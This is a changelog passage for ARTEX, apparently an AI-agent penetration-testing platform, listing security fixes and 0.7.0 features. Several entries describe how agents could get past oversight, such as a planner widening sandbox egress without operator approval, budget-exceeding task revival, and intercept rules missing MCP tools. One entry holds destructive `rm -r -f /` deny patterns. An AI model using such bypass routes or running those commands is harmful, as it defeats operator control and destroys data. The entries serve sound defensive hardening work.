- **`GET /api/traffic/exchange` reports which capture it returned**: the response carried only the raw `req`/`resp` text and stream counters, so a caller holding an exchange id could not tell which exchange the bodies came from or when it was captured. It now also returns `id` and `ts` (Unix seconds) from the exchange's metadata row. The bench-v2 R2 check needs that timestamp to credit a finding's `traffic_ref`, and without it every referenced capture was rejected as `traffic_ref_missing_timestamp`, leaving detection rate and precision at zero for any run with traffic verification on (the default; `--skip-traffic-verify` opts out).
- **Ollama accepts the Main Agent's tools**: the `summary` pattern in the `record_fact` schema was unanchored, and Ollama refuses the whole request with HTTP 400 ("Pattern must start with '^' and end with '$'") when it turns a schema into a grammar, so the first turn failed. The pattern is now anchored and still means "contains a non-whitespace character", multi-line summaries included. A test fails on any unanchored pattern in the schema. Based on the approach in #599 by @Layfate (#595).
- **`traffic_get` keeps compressed binary responses encoded** (follow-up to #606): the decoded view judged a body as binary only by a NUL byte in its first 512 bytes, so a gzip `application/pdf` without one was shown as text. It now uses the response `Content-Type` as well, the same check the body index applies. The response head is read before the body, so an exchange without a `Content-Encoding` no longer loads its spilled blobs, and the request blob is never loaded.
- **`traffic_search` host matching**: a port search such as `host:8443` matched any capture of that host whose URL quoted `host:8443` in its query string (`?next=http://host:8443/`, typical of open-redirect and SSRF probes), because the authority prefix was not anchored to the scheme. It is now anchored to `http`, `https`, `ws` and `wss`. The recorded host keeps the client's case while the search is lowercased, so a capture of `https://Mixed.Example.com/` was not found by any host search; the comparison now ignores case. A compressed body with a bad checksum or trailing garbage now keeps the text decoded before the error instead of dropping out of the index, and the store directory guard on host delete ignores case for case-insensitive filesystems.
- **Browser capture keeps a bounded request map**: unfinished debugger requests are capped at 500, and a request that fails to load is dropped instead of waiting for eviction. A stored body longer than 256K JavaScript characters is cut and marked `[truncated by extension]`. That count is UTF-16 code units, not bytes; the server still enforces its byte cap on ingest.
- **The capture proxy no longer holds a response while indexing it** (#542): recording wrote the trigram full-text index of each body (up to 4 MiB) before the client got its response, so a 1 MB script added about 160 ms to its own response. The index text is now committed with the exchange into `ex_fts_pending` and indexed by a background worker; with the indexer idle, recording a 1 MiB script takes about 5 ms. Under a burst of large bodies a recording can still wait behind the entry being indexed, since both need the recorder's write lock. Body searches wait (up to 30 s) for entries queued before them, so they still find every exchange recorded before the search. Entries left by a crash or a stop are indexed on the next start, and shutdown no longer drains the queue. An entry whose exchange was deleted after it was queued is dropped.
- **Host-filtered traffic searches no longer sort a host's whole history**: the capture index had `host` and `ts` indexed separately, so `traffic_search` and `Search` (`WHERE host=? ORDER BY ts DESC`) sorted every exchange of the host to return the newest few, and the host picker (`Hosts()`, polled every 5 s) scanned the table. A `(host, ts)` index replaces the `host` one. With 45k exchanges on one host, a host search drops from about 42 ms to 0.04 ms and the host list from 20 ms to 8 ms. The traffic page's own list (`Page()`) is unchanged. The index is built once, synchronously, on the first start after upgrading; on a store with millions of exchanges that delays startup and needs temporary disk space about the size of the index.
- **The SOCKS5 listener refuses non-loopback clients for every auth method**: username/password was offered to any client and accepted any credentials, so a remote client got past the loopback-only rule for no-auth by offering method `0x02`. Credentials are still not verified (the username carries only the pace marker), so both methods are now accepted from loopback clients only; binding `ARTEX_SOCKS5_ADDR` to a non-loopback address no longer exposes an open proxy.
- **Request bodies labelled multipart are capped**: the 32 MiB body cap skipped any request with a multipart `Content-Type`, so a JSON handler reading the body directly could be sent an unbounded body. Multipart bodies now get an upload-sized cap (the largest limit an upload handler sets).
- **The `traffic_search` host example no longer names a real IP**: the tool description shown to the model used a routable third-party address; it now uses `192.0.2.10` (RFC 5737).
- **Custom-tool placeholders are substituted once**: `renderTemplate` replaces each `{name}` in the original template only. A value that itself contains `{other}` stays text, including after shell quoting, and an unknown placeholder is left as written.
- **Traffic host delete leaves the store directories in place**: a requested host whose sanitized name is `_index`, `_blobs`, `_ca`, `_delete_staging`, `.`, or `..` is not used as a directory. Those paths are the capture index, the blob store, the MITM CA, the delete staging area, or the traffic directory itself. Index rows for that host are still removed.
- **Asset insert applies the JSON body cap**: `POST /api/assets` decodes through the shared JSON limit, including a `multipart/` request that the upload middleware leaves uncapped. A body over the cap is rejected before the database is touched.
- **The LLM connection test honours the output-cap field name**: `POST /api/llm/test` never read a profile's `max_tokens_field`, so the Test button always sent the cap as `max_tokens`. An OpenAI reasoning model (o-series, GPT-5) rejects that with `unsupported_parameter` and a 400, so a profile set to `max_completion_tokens` failed the test even though conversations with it worked. The test now resolves the field from the form, falling back to the stored profile for the list-view test button, and normalises it the same way a profile save does (only the openai format with `max_completion_tokens` is kept).
- **Skill endpoints no longer return database driver text**: a failure loading skill usage, missing-skill stats, or skill visibility is logged on the server and the client receives a fixed message.
- **Hook `ReplaceAll` counts against the memory budget before it runs**: `strings.ReplaceAll`, `bytes.ReplaceAll` and `regexp.ReplaceAllString` built their result first and charged it after, so a hook that repeats a long string over many matches allocated far past the 4 MiB budget. With 1 MiB replaced into each byte of 1 MiB, the runtime asked for 1 TiB and the server process exited with `fatal error: runtime: out of memory`, in a dry run as on live traffic. The size of the result is now charged before it is built, and the hook stops with the memory limit.
- **Agent list tools cap their page size**: `list_worker_traces`, `list_assets`, and `list_untested_assets` clamp a model-supplied limit or page size to 100, and clamp the page number and offset. A limit is no longer used raw as a slice capacity or a SQL page size.
- **Legacy MCP SSE refuses an overlong line**: the endpoint announcement and the legacy event reader stop a line that grows past the existing JSON-RPC buffer cap, instead of buffering it with an unbounded read.
- **The LLM connection test sends no tools**: the test passes an empty tool list, but the agent SDK still added its background-task tools (`TaskOutput`, `TaskStop`, `TaskList`, `Monitor`), so some models answered with a call to one of them or with tool-like text instead of `OK`, and a local reasoning model could spend the whole 30-second budget deciding whether to use them. The test now turns those tools off, the same way goal decomposition does (#526).
- **Missing Docker buildx is reported before the build**: without the buildx plugin, Compose only warns and falls back to the legacy builder, which fails on the Dockerfile's first `FROM --platform=$BUILDPLATFORM` with `failed to parse platform`. `install.sh` (all-Docker) and `update.sh` (Docker update) now check `docker buildx version` first and stop with an install hint, and the automatic Docker install on apt-based distros not covered by get.docker.com installs the buildx package as well. The README Docker section names buildx as a requirement.
- **A goal URL followed by punctuation is still seeded**: a goal such as `Assess http://juiceshop:3000.` no longer logs `could not parse a target host/IP` and skips the site. Trailing punctuation, including full-width `。` and a closing bracket that has no matching opener, is trimmed from the URL before it is parsed, so `http://[::1]` is left alone. The scheme the goal names is kept and a final period does not end up in the host.
- **Task timeout triggers fire for every task**: `on_task_timeout` used the task id as a watermark, but tasks time out in deadline order. Once a newer task timed out first, an older task that timed out later was never fired for. Fired timeouts are now kept in a persisted set, like met goals; on first start the set is seeded with the tasks already timed out, so nothing replays.
- **A named pipe in the task workspace no longer hangs the archive worker**: packing opened every non-directory entry, and opening a FIFO blocks until a writer appears, so the single archive worker stopped there and every later archive, restore and delete job waited behind it. A socket failed the archive instead, and a device was packed but refused on restore. The packer now skips every entry that is neither a directory nor a regular file, as it already did for symlinks.
- **Task form does not keep test-account secrets on screen**: after a task is created the credential rows are cleared, and the password field is masked.
- **LLM connection-test logs stay one line**: the response body written by a connection test has CR and LF replaced with spaces before it is logged, so the body cannot start a second log record.
- **Benchmark judge validation**: grading and the judge's falsification battery require one verdict per ground-truth ID, actual boolean decisions and gates, and matches to the supplied scanner findings. Invalid grading responses use the existing three-attempt budget and abort without writing scores, rather than counting duplicate IDs or truthy strings such as `"false"`.
- **Live log subscribers can no longer crash the process**: a client disconnect closes its log channel. The sink now delivers a line while it still holds the subscriber lock, so that close cannot land in the middle of the send.
- **Notification delivery ignores HTTP_PROXY**: the dial guard checks the address it connects to. An environment proxy made that address the proxy, so a link-local target could still be reached. Notification HTTP now connects directly.
- **Captured traffic blobs are owner-only**: HTTP and raw-stream bodies spilled out of the database are written `0600`, and their bucket directory is `0700`. An existing blob is tightened when it is seen again.
- **Asset URLs drop userinfo when parsing fails**: a URL `url.Parse` rejects is no longer stored unchanged. The `scheme://userinfo@` prefix is removed first, so a password in that prefix does not land in the asset row.
- **Hook `==` keeps the fraction of a float**: comparing a float with an integer truncated the float first, so `1.5 == 1` and `-0.5 == 0` were true. A number decoded by `json.Decode` is a float, so a hook testing `m["amount"] == 0` matched `{"amount":0.5}`. A float on either side is now compared as a float.
- **Hook `range` counts against the memory budget**: ranging over a body, slice, string, or map charges the iteration before the loop. A body larger than the hook budget now stops with the memory limit instead of allocating one element at a time with no check.
- **Chat upload name search stops**: choosing `name`, `name-1`, `name-2`, … now returns an error when the filesystem rejects the path or after 10000 collisions, instead of looping while `Stat` keeps failing.
- **Uploads do not follow a symlink**: chat and workspace uploads `Lstat` the destination and refuse to write when it is already a symlink. A dangling link is no longer treated as a free name.
- **Hardening follow-up for the upload and capture fixes**: existing spill blob directories and files are tightened on startup, hook `range` charges 32 bytes per pair, and uploads open with `O_NOFOLLOW` on Unix. The Windows upload path keeps the `Lstat` check.
- **Docker Compose database passwords with URL-special characters**: `docker-compose.yml` no longer pastes `POSTGRES_PASSWORD` into `ARTEX_PG_DSN`. The server builds the URL from `ARTEX_PG_HOST`, `ARTEX_PG_PORT`, `ARTEX_PG_USER`, `ARTEX_PG_PASSWORD`, `ARTEX_PG_DBNAME` and `ARTEX_PG_SSLMODE`, percent-encoding the user and password, so `/`, `?`, `%`, `@`, `:` and spaces connect. An explicit `ARTEX_PG_DSN` still wins and is not rewritten. `ARTEX_PG_PASSWORD` is removed from the environment with the other startup secrets (#450).
- **A CORS proof must use a browser-serialized origin and a matching response**: a finding could reach `verified` when the bound exchange carried an `Origin` header no browser sends, or a response that never authorized that origin, because verification only checked that the quoted body was present. CORS-class findings now parse the bound request and response heads, require an RFC 6454 serialized origin, and require `Access-Control-Allow-Origin` to be that exact origin or `*` without credentials; otherwise the finding stays `unverified` with the reason in the verification note. The check reads the finding's own class, so other verification paths are unchanged (#720).
- **Egress stops retrying JavaScript bot-mitigation checkpoints**: a `403`, `429` or `503` serving a Vercel, Cloudflare or AWS WAF challenge was treated as a rate limit and retried with backoff, spending the request budget and model tokens on responses a raw HTTP retry cannot get past. An explicit mitigation header, or a Vercel challenge marker in the first 8 KiB of the body, now closes the response and returns a `BotCheckpoint` error that points the agent at browser tooling. Ordinary `429`/`503` rate limits and plain `403` responses keep their retry behavior (#721).
- **Run budgets now bound planner rounds and revive loops** (#705): a task could exhaust its run budget while planner rounds kept starting, and an agent-driven `set_goals` could revive a timed-out task indefinitely, which is how the report reached 18.4M tokens against a 250k cap. A normal planner round now starts only when the remaining budget covers the planner estimate plus the next worker, each round has its own turn allowance and usage meter, and once lifetime spend passes the task budget plus the wrap-up reserve the settle sequence skips the final planner round instead of spending more. Automatic agent revival refuses timed-out, settling and budget-exhausted tasks; an operator resume from the console or the chat still works while no run budget is exhausted. A task without a configured budget behaves exactly as before (#705, #714).
- **Chat uploads are anchored in the data directory** (GHSA-r7q2, GHSA-7h5v): `POST /api/chat/upload` created `uploads/` and wrote through the joined path, so an exec process that owns the task workspace could replace the directory with a symlink and make the panel write operator uploads outside it. Every upload is created and written through `os.OpenRoot` on the data directory, each path component is verified with `Lstat`, and the file is opened with `O_CREATE|O_EXCL`, so a symlinked `uploads/` is refused and an existing file is never followed or overwritten.
- **Task archive journals are validated before any move** (GHSA-fqvh): the staging and restore journals were trusted, so a planted `journal.json` could make the panel `MkdirAll` and `Rename` arbitrary paths as root. Archive id, task id, every `Relative` under `payload/files`, and every `Source`/`Destination` against the server-derived task, spill and transcript paths are checked before a move, and `archives` is no longer reachable through the workspace API.
- **Workspace writes are race-free** (GHSA-3p3q): `wsWrite`, `wsMkdir` and `wsUpload` resolved the path and then wrote to it, so replacing a parent with a symlink between the check and the write escaped the workspace. They now create, write and rename through `os.OpenRoot` on the data directory, with each component verified as a real directory.
- **Sandbox cleanup proves removal before reporting success** (GHSA-cqpr): `Kill` and `Delete` ignored Docker transport and status failures, so a worker or egress proxy could survive Pause/Delete while the control plane cleared its identifiers and returned success. Container and network removal now return errors (404 counts as proven absent), `Kill` clears the worker ID only after the container is stopped or absent, `Delete` kills from the captured state and unpublishes the task only after every resource is proven gone, cleanup uses a fresh bounded context instead of the cancelled request, and a per-task mutex serializes concurrent cleanup. A failed cleanup returns a retryable error.
- **Company egress is frozen at operator approval** (GHSA-4m9x): an approved `kind='company'` task scope expanded at run time from live `company_scope` and attributed assets, and the planner's `add_company_scope` writes both, so one approval followed by a scope write widened sandbox egress without a new decision. Migration `0024_task_scope_egress.sql` adds `task_scope_egress`; the domains and CIDRs are materialized when the operator approves the company and `taskSandboxRunInfo` reads only that snapshot. Existing grants are backfilled with their current inventory, and re-approving the company refreshes the snapshot.
- **DNS enrichment uses the deployment resolver** (GHSA-g68q): enrichment queried `dnsx.DefaultResolvers` (Cloudflare, Google, Quad9, OpenDNS) regardless of the configured proxy, sending target hostnames and timing outside the approved egress path. `ARTEX_DNS_RESOLVERS` selects the resolvers: unset uses `/etc/resolv.conf`, `off` disables enrichment, a list restricts it, and no usable resolver keeps enrichment disabled instead of falling back to a public one.
- **Model clients refuse cross-origin redirects** (GHSA-77xh, GHSA-h7g8): a model client built without an explicit redirect policy followed any 30x and replayed the body and credential headers at the new host. Same-origin redirects remain; every other hop is returned as the final response. The GHCR compose file also defaults to the released 0.7.1 images instead of `latest`, the Playwright skill installs the pinned `@playwright/cli@0.1.22`, and the API-recon skill uses `npm ci --ignore-scripts` against its lockfile. Digest pinning of base images and Norma's framework-internal hardening remain tracked in the fork.
- **The LLM connection test goes through the model URL guard** (GHSA-39w9): `POST /api/llm/test` accepted any `base_url` and proxy, made the request, and returned the reply or the provider error text, while `/api/llm/models` was already guarded. Both URLs are validated now, every connection and redirect is re-checked at dial time, and the `*_PROXY` environment is ignored. Only public addresses are accepted; a local model server is tested by adding its exact `host:port` to `ARTEX_LLM_PRIVATE_ENDPOINTS`, and SOCKS5 proxies are refused because the guard cannot see the destination behind them.
- **Target fingerprint dials through the pinned target gate** (GHSA-589f): the fingerprint client used `http.DefaultTransport`, so the environment proxy and a fresh DNS answer could reach a private or metadata address after the pre-check. It now uses its own transport, never the `*_PROXY` environment, and dials through the gate's pinned dialer.
- **0.0.0.0/8 is not a public address** (GHSA-663x): `ValidateExemptionHost` and `IsNonPublicAddr` accepted `0.0.0.0/8`, so `0.0.0.1` could be exempted from the target gate or used as a model endpoint. The range is rejected.
- **The recording proxy keeps hosts on separate upstream connections** (GHSA-q37j): with capture enabled, a plain-HTTP request for a second host reused the first host's upstream connection, Cookie and Authorization headers included. A request for another host now takes a separate client and dials its own host.
- **`update_finding_report` is scoped to the caller's task** (GHSA-ph8r): the tool wrote and verified by node id with no ownership check, so any agent holding it could overwrite another engagement's report. It now refuses a finding that belongs to another task, keeps inherited findings read-only, and fails closed without a task context.
- **Intercept rules reach deferred and MCP tools** (GHSA-f7fv): the hook only saw `ExecuteExtraTool`, so a deny or ask rule keyed on the real custom or MCP tool never matched. The wrapper input is unwrapped and the rules and the persistence approval are evaluated on the inner call, keeping the stricter of the two decisions.
- **The custom-tool test endpoint applies the rules and writes the audit** (GHSA-m27c): it dispatched the rendered command, script or URL without evaluating the intercept rules or recording the decision. It now runs the built-in and operator rules on the text it is about to run, refuses a deny or an unanswered ask, and logs the decision.
- **Custom script tools pass the target gate** (GHSA-8g8c, script half): `runScriptTool` only ran the stateful check, so a gated task could run a script that reaches any destination. The script text goes through the same destination gate as a command before the interpreter starts.
- **`config.json` stays at 0600** (GHSA-8g8c, install half): the installer wrote the file with the ambient umask and a non-root start returned before the permission tightening. The installer chmods it and the start path tightens it before anything else.
- **The `rm -rf` rule matches separated flags** (GHSA-2crf): the built-in rules required `rf` in one token, so `rm -r -f /`, `rm -R -f /` and `rm -f -r /` passed. Both seeded patterns accept combined and separate flags, and a new seed version rewrites the old pattern on existing installs without touching operator-edited rules.
- **Task scope reads require operator approval** (GHSA-53wc): the asset, company and lesson read paths still honoured agent-written `task_scope` rows, so the planner could widen what it reads. Those reads now require `approved_by_operator`, like the sandbox egress; the coverage ledger still counts every row.
- **Asset block rules match canonical addresses** (GHSA-3vq4, GHSA-v6j2): `exact_ip`, `exact_domain` and `fuzzy_ip` compared raw strings, so an expanded IPv6, a trailing dot or an uppercase domain silently failed open. Both sides are canonicalized for matching and at save.

- **The installer and the updater normalize a CRLF `.env`**: a Windows checkout writes the file with CRLF, so every value carried a trailing `
`; compose then reported the required `ARTEX_RUNNER_TOKEN` as empty and the image build failed before anything started. Both scripts convert `.env` to LF first, and the token check ignores whitespace.
- **Workspace reads, listings, downloads and deletes are anchored on the data directory** (hardening follow-up to GHSA-3p3q): the handlers resolved a path and then used it, so a parent swapped for a symlink after the check could redirect a read, a download or a delete. They now use `os.OpenRoot`, require every parent component to be a real directory, refuse a final symlink for reads and allow only the link itself for delete; `wsRead` opens once, rejects non-regular files (a planted FIFO blocked the handler) and reads through the size limit, and archive staging renames go through `os.Root` as well.

### Other changes since 0.6.0

The full commit list is in the compare view. The notable changes not already detailed above:

- **Sessions and authentication**: sessions issued before a password change are rejected (#301); password-change guesses are rate-limited (#343).
- **Interception and scope**: `insert_assets` is refused when the intercept rules cannot be loaded (#336); an allow is recorded only after the gate decides (#355); target pins stay name-only behind a proxy (#370); deny and ask argv rules match across compound commands (#377); always-allow is denied for git, cmake, ctest and cpack (#385); `ExecuteExtraTool` and `Monitor` are gated by default (#389).
- **Workspace, network and execution boundaries**: `ask_operator` image paths are confined to the task directory (#337); workspace and skill paths are confined against symlink escapes (#372); the capture CA and index stay out of the workspace file API (#387); the model-list endpoint blocks SSRF (#390); agent execution is contained with the executor UID drop (#395); the optional DNS-driven egress allowlist is available as a compose overlay (#418).
- **Traffic and evidence**: WebSocket and SSE messages are recorded and shown (#254, #255); an edited request can be replayed through the recording proxy (#258); rewrite rules apply in the capture proxy (#309); rewrite provenance is recorded on snapshots and archives (#392, #394, #399); HAR 1.2 import and export are available (#412); SOCKS5, transparent TCP, UDP recording and constrained tampering hooks are opt-in (#431, #432, #433, #434); `record_fact` ties evidence to recorded activity and captures (#441).
- **Data and export**: formula cells are neutralized in the findings CSV export (#340); asset DSL length and parenthesis depth are bounded (#353); keyword-value and query DSN passwords are masked (#354); CR and LF are rejected in ingested methods and headers (#344).
- **Third-party code and install**: acquiring third-party code can require explicit operator approval (#417); the runtime image adds more recon staples (#442); `install.sh` stops using get.docker.com on unsupported distributions such as Kali (#443).

## [0.7.0] - 2026-11-21

Agent-driven traffic capture (SOCKS5, transparent TCP and raw UDP), operator tampering hooks with their admin panel, the agentic injection and proof hardening from the #124 audit, LLM context telemetry and the worker cache-prefix split, capture-proxy rewrite rules, HAR import and export, and a large security batch across the interception gate, sessions, logs, the workspace file API and the model endpoint probe.

### Added

- **Traffic > Hooks admin panel (P4.2 PR2)**: the Traffic page gains an operator-only Hooks tab for the constrained Go tampering hooks: list, create (always created disabled), edit, delete, toggle, version history with rollback, and a dry-run against a captured exchange or a synthetic input. A dry-run shows the mutated request or response, the fields the hook changed, and the per-line trace, with masked fields shown as their keyed HMAC. Binary and compressed bodies are flagged and skipped, bodies over 1 MiB are flagged, and the UI never renders hook or exchange text as HTML (#435).
- **Concurrent multi-LLM worker rotation** (#270): a task can rotate several bound LLM profiles across its workers, with per-lane exhaustion tracked and shown on the task controls.
- **Encrypted S3 archive storage** (#285, #318): an optional S3 backend stores task archives encrypted, connects with the existing archive lifecycle, and lets an interrupted archive job be recovered on the next start.
- **Turkish and Simplified Chinese UI, optional Neon theme** (#346, #413, #401): the web console gains a translation layer with a Turkish and a Simplified Chinese locale, and an opt-in Neon theme preset in Settings.
- **Readiness probe** (#363): `GET /api/ready` checks PostgreSQL and reports readiness separately from the health route.
- **Operator console browser protections** (#349): the embedded console restricts framing to the same origin and keeps referrer information on the same origin.
- **Target noise governor**: one shared egress governor paces ARTEX's own HTTP requests (WebFetch, the http custom tools and the enrich probe) against a noise profile (`off` by default, `quiet`, `balanced`, `aggressive`): a per-host token bucket with jitter, per-host and global in-flight caps, 429/503 backoff, GET deduplication with a short cache, and a configurable target User-Agent (`ARTEX_TARGET_USER_AGENT`). Off is a strict passthrough (#205).
- **Low-and-slow prompt block**: when a noise profile is set, the planner, worker, main agent and chat prompts carry the per-host limits of the profile and the exact rate or delay flags for nmap, nuclei, httpx, katana, ffuf, dalfox and sqlmap; with the profile off the prompts are unchanged (#212).
- **Noise profile at runtime**: System settings has a **Target noise** card. It sets the profile (`off`, `quiet`, `balanced`, `aggressive`) through the `noise_profile` setting, which takes precedence over `ARTEX_NOISE_PROFILE`. The change applies to the next WebFetch, http custom tool and enrich request, and to the next agent prompt, without a restart. The card also shows the per-host counters, which `GET /api/settings/noise` returns (#233).
- **Bash requests paced through the capture proxy**: with traffic capture on, the Bash proxy URL carries a marker userinfo. The recording proxy paces each request of a marked connection by the noise profile's per-host rate and jitter, and counts it, before it goes upstream. This applies inside CONNECT tunnels too. WebFetch, the http custom tools and enrich keep the unmarked URL and are not paced twice. The proxy now drops `Proxy-Authorization` from every request it forwards or records. This is best effort: only clients that honour the proxy are covered, with capture on (#234).
- **Hierarchical budgets**, off by default: a task budget and a per-intent budget take the minimum of their own budget and the parent's remaining budget above the wrap-up reserve, planner calls count inside the task, and reaching the reserve forces a wrap-up (#206).
- **Coverage ledger**: the worker records what it examined, ruled out or left open for each surface and risk class with `record_coverage`; gaps, unexamined classes and completeness appear in the planner context, `GET /api/tasks/{id}/coverage`, the coverage card and the Markdown report (#207).
- **Closed-question judge**: the LLM fallback judge answers eight fixed questions that the code owns and the code takes the decision; every failure now leads to ask instead of allow, and the previous behaviour stays available as `llm_judge_mode = freeform` (#208).
- **argv interception rules**: a new `match_type = argv` matches the parsed prefix of a Bash command exactly, and a pending Bash approval can create such a rule in one click; a code-owned denylist refuses programs where a prefix would allow arbitrary code (#210, #211).
- **Scanner output ingestion**: `ingest_scan_output` parses nmap XML, nuclei JSONL, httpx JSONL and ffuf JSON, and writes assets and facts deterministically, so the model never reads the raw output (#214, #215).
- **bbot ingestion**: a typed parser splits bbot JSONL events by `scope_distance`, only in-scope events go through `insert_assets`, and `ingest_bbot` reads the file line by line with a 64 KiB cap (#199, #200).
- **Tool RAG**, off by default: when the bound tool list of an agent is large, only the subset relevant to the current intent is injected, as a projection that never adds or edits a tool (`ARTEX_TOOL_RAG`) (#204).
- **Fact provenance**: `record_fact` takes a closed `source` enum (default `inference`) and every fact carries the server-set `origin`, both shown in `recent_facts`, `list_facts` and `expand_digest` (#194).
- **Per-message nonce envelope**: agent- and target-derived fields reach the planner and worker user messages inside a code-owned data envelope with a random nonce per message; operator input stays outside it (#195).
- **Intercept risk score and batch approval**: a deterministic risk score (low, medium, high) is shown on each pending approval, and up to 100 pending decisions can be settled in one call, each through the existing single-decision path (#232).
- **`ask_operator` target warning**: a request whose question names a host or URL outside the goal targets is tagged as containing target-derived text (#197).
- **Opt-in update banner**: `ARTEX_UPDATE_CHECK` makes the backend check the latest GitHub release at most once per 24 hours and the UI show a banner; off by default (#202).
- **Release provenance**: release archives carry GitHub build provenance attestations and a CycloneDX SBOM (`gh attestation verify <zip> --repo BaaRai/ARTEX`); release notes are the matching `CHANGELOG.md` section (#219, #201).
- **Opt-in constrained Go tampering hooks — backend, API & trace (P4.2 PR1)**: opt-in behind `ARTEX_TAMPER_HOOKS_ENABLED=1` (off by default; flag off loads zero hooks and keeps the no-hook baseline unchanged). Adds a small, deterministic, zero-dependency Go-subset evaluator (`traffic/hookvm`, parsed via `go/parser` with sorted map iteration, hard 100k step / 25 ms per-hook / 100 ms per-phase / 4 MiB memory bounds, and AST rejection of FS/network/exec/env/time/rand/goroutine/channel/defer/goto/global-var/pointer/switch constructs). Operator-only hooks (never an agent tool) are stored sealed at rest in `traffic_tamper_hooks` and `traffic_tamper_hook_versions` (migration `0011_traffic_tamper_hooks.sql`), managed via `/api/traffic/hooks*` (CRUD, toggle, version history, rollback, dry-run), prefiltered with `traffic/rewrite` matchers, executed after declarative rewrite rules per phase (fail-open only in 0.7; binary/compressed/>1 MiB bodies skipped; tainted sensitive fields stay HMAC-masked), and traced in SQLite `exchange_rewrites` (`source_kind`, `hook_id`, `hook_version`). See `docs/traffic-tamper-hooks.md`.
- **Opt-in SOCKS5 UDP ASSOCIATE & raw UDP recording (P4.1c)**: when traffic capture is enabled, setting `ARTEX_SOCKS5_UDP_ENABLED=1` enables RFC 1928 `UDP ASSOCIATE` (`0x03`, IPv4 first) on the SOCKS5 listener (off by default: with flags off no listener starts; with SOCKS5 TCP on and UDP off, `UDP ASSOCIATE` returns `0x07` and no UDP socket is opened). Enforces per-datagram destination policy before forwarding using the existing target gate (`intercept.Interceptor.ResolveUDP4` / `intercept.PinnedUDP4Resolver`) and egress governor (`egress.Do`), dropping denied datagrams without passthrough; bounds associations (`UDPMaxDatagrams`, `UDPMaxBytes`, `UDPIdleTimeout`) and tears them down with the TCP control connection; drops `FRAG != 0` with no fragmentation reassembly; and records each forwarded datagram individually in SQLite `raw_udp_datagrams` with capped previews and atomic `_blobs` refs without writing HTTP `exchanges` rows or PG migrations. Transparent UDP (`IP_RECVORIGDSTADDR`) is deferred to C2. See `docs/traffic-socks5-udp.md`.
- **Opt-in Linux transparent TCP inbound & raw TCP recording (P4.1b)**: on Linux when traffic capture is enabled, setting `ARTEX_TRANSPARENT_TCP_ENABLED=1` (loopback `127.0.0.1:1081` by default) or `ARTEX_TRANSPARENT_TCP_ADDR=<ipv4:port>` starts an IPv4 transparent TCP listener fed by operator-managed `iptables`/`nftables` `REDIRECT` rules (off by default; ARTEX never touches the host firewall; root/`CAP_NET_ADMIN` is required only for the operator's redirect rules; IPv6 is not covered). Recovers original IPv4 destinations via `SO_ORIGINAL_DST` with self-redirect loop protection, reuses the P4.1a target gate (`intercept.Interceptor.DialSOCKS5`), egress governor (`egress.Do`), half-close relay bounds, and SQLite `raw_tcp_streams` store (atomic `_blobs` spill, no HTTP `exchanges` row, no PostgreSQL migration). See `docs/traffic-transparent.md`.
- **Opt-in SOCKS5 inbound proxy & raw TCP recording (P4.1a)**: when traffic capture is enabled, setting `ARTEX_SOCKS5_ENABLED=1` (loopback `127.0.0.1:1080` by default) or `ARTEX_SOCKS5_ADDR=<addr>` starts an RFC 1928 SOCKS5 `CONNECT` listener alongside the HTTP recording proxy (off by default; HTTP proxy and agent proxy env vars are unchanged; listener does not start if traffic recording is disabled). Accepts loopback no-auth and RFC 1929 username/password without verifying credentials (carrying `artex-pace` in the username; binding to a non-loopback address therefore exposes an unauthenticated proxy, though the target gate and governor still apply), rejects `BIND`/`UDP ASSOCIATE` with `0x07`, enforces the existing target gate (`intercept.Interceptor.DialSOCKS5` / `intercept.PinnedDialer`) and egress governor (`egress.Do`) before dialing, relays half-close-aware TCP with concurrency/byte/idle/handshake bounds, and records one row per connection in SQLite `raw_tcp_streams` with capped directional previews and atomic (temp+rename) `_blobs` refs without writing HTTP `exchanges` rows. See `docs/traffic-socks5.md`.
- **Opt-in worker cache-prefix split (P3.5 Phase C)**: setting `ARTEX_CACHE_PREFIX=1` (off by default) splits the `worker` system prompt at `DynamicBoundary = 1` into a sibling-shareable static prefix (`body + untrustedContentTail + workerTrafficBlock`) and a per-intent dynamic suffix (`workerArtifactSpec(runDir)` through `<available-deferred-tools>`) without reordering sections or altering the visible joined prompt text. Planner, mainagent, chat, and goals are unchanged; custom worker prompts referencing `{{.Now}}` remain volatile in the static segment. See `docs/context-telemetry.md`.
- **Opt-in LLM context size telemetry (P3.5 Phase A)**: setting `ARTEX_CONTEXT_TELEMETRY=1` (off by default) records per-call request section byte sizes (`system_static`/`system_dynamic` split at `DynamicBoundary`, serialized `tools`, `messages` by role, `tool_result` subset, and `last_message_bytes`), tool/message counts, and token/cache usage in the new `llm_context` table (migration `0009_llm_context.sql`), with zero prompt/behavior change and zero content stored, independent of `llm_record`. `GET /api/llm/context/summary` aggregates input percentiles (`p50`/`p90`/`p99`), pro-rata section shares over real `input_tokens`, `cache_read/input` ratios by `(worker, model)`, and top tasks. See `docs/context-telemetry.md`.
- **HAR 1.2 traffic import and export**: `POST /api/traffic/import/har` imports raw HAR 1.2 JSON captures (up to 32 MiB / 2,000 entries / 32 MiB decoded bodies) with deterministic `har-<sha256>` IDs (and `_artexExchangeId` preservation for ARTEX exports so distinct same-second exchanges round-trip without collapsing), base64 decoding, `postData.params` and `cookies` array fallbacks, URL userinfo stripping, blob spilling above 256 KiB, and full-text indexing, without applying capture rewrite rules (`exchange_rewrites` stays empty); per-entry errors are reported alongside `imported`/`skipped`/`failed` counts. `GET /api/traffic/export/har` exports filtered traffic (reusing the `GET /api/traffic` filters) as a compliant HAR 1.2 document (with explicit unknown placeholders for unrecorded timings and header sizes) in stable `(ts, id)` order, encoding UTF-8 bodies as text and binary bodies as base64, capped at 1,000 entries / 20 MiB raw headers+bodies (31 MiB JSON backstop, guaranteed under the 32 MiB import limit) with explicit truncation reporting via `X-ARTEX-HAR-*` headers and `_truncated`/`_truncatedReason`/`_totalMatched` fields. The Traffic page adds **Import HAR** and **Export HAR** controls. See `docs/traffic-har.md`.
- **Capture-proxy rewrite rules, storage and API**: `GET`, `POST`, `PUT` and `DELETE /api/traffic/rewrite-rules` and `POST /api/traffic/rewrite-rules/{id}/toggle` manage rules that match a request or a response (method, host, URL, headers, body, status) and describe a rewrite (method, path and query, headers, body, status). Rules are validated on save, limited to 100 of which 50 enabled, created disabled, and stored in the new table `traffic_rewrite_rules` (migration `0005_traffic_rewrite_rules.sql`) with `matchers` and `actions` encrypted at rest. The value of an action marked `sensitive` is never returned, and an update sent without it keeps the stored one. The server compiles the enabled rules at startup and after every change and hands the snapshot to the proxy. The proxy applies them from the next entry. See `docs/traffic-rewrite-rules.md`.
